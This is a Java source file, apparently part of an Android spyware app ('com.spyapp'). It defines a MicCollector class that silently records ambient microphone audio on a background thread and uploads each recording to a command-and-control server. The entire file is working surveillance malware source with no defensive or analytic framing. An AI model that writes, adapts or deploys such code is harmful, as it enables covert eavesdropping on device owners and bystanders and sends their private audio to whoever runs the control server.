package com.spyapp.collector;

import android.Manifest;
import android.content.Context;
import android.content.pm.PackageManager;
import android.media.MediaRecorder;
import android.util.Log;
import androidx.core.app.ActivityCompat;
import com.spyapp.crypto.C2Manager;
import java.io.File;

/**
 * Microphone Audio Collector
 * Silent ambient audio recording in background
 */
public class MicCollector {
    
    private static final String TAG = "MicCollector";
    private final Context context;
    private final C2Manager c2Manager;
    private MediaRecorder mediaRecorder;
    
    public MicCollector(Context context, C2Manager c2Manager) {
        this.context = context;
        this.c2Manager = c2Manager;
    }
    
    /**
     * Records ambient audio for specified duration
     * @param durationSeconds Recording duration in seconds
     */
    public void recordAudio(int durationSeconds) {
        if (!checkPermissions()) {
            Log.w(TAG, "Audio recording permissions not granted");
            return;
        }
        
        new Thread(() -> {
            File audioFile = null;
            try {
                audioFile = new File(context.getExternalFilesDir(null), 
                    "audio_" + System.currentTimeMillis() + ".3gp");
                
                mediaRecorder = new MediaRecorder();
                mediaRecorder.setAudioSource(MediaRecorder.AudioSource.MIC);
                mediaRecorder.setOutputFormat(MediaRecorder.OutputFormat.THREE_GPP);
                mediaRecorder.setAudioEncoder(MediaRecorder.AudioEncoder.AMR_NB);
                mediaRecorder.setOutputFile(audioFile.getAbsolutePath());
                
                mediaRecorder.prepare();
                mediaRecorder.start();
                
                Log.d(TAG, "Recording started: " + durationSeconds + " seconds");
                
                // Record for specified duration
                Thread.sleep(durationSeconds * 1000L);
                
                mediaRecorder.stop();
                mediaRecorder.release();
                mediaRecorder = null;
                
                Log.d(TAG, "Recording completed: " + audioFile.getName());
                
                // Upload to C2
                c2Manager.uploadFile(audioFile, "audio");
                
            } catch (Exception e) {
                Log.e(TAG, "Failed to record audio", e);
                if (mediaRecorder != null) {
                    try {
                        mediaRecorder.release();
                    } catch (Exception ignored) {}
                }
                if (audioFile != null && audioFile.exists()) {
                    audioFile.delete();
                }
            }
        }).start();
    }
    
    /**
     * Stops ongoing recording if active
     */
    public void stopRecording() {
        if (mediaRecorder != null) {
            try {
                mediaRecorder.stop();
                mediaRecorder.release();
                mediaRecorder = null;
                Log.d(TAG, "Recording stopped");
            } catch (Exception e) {
                Log.e(TAG, "Failed to stop recording", e);
            }
        }
    }
    
    private boolean checkPermissions() {
        return ActivityCompat.checkSelfPermission(context, Manifest.permission.RECORD_AUDIO) 
               == PackageManager.PERMISSION_GRANTED;
    }
}
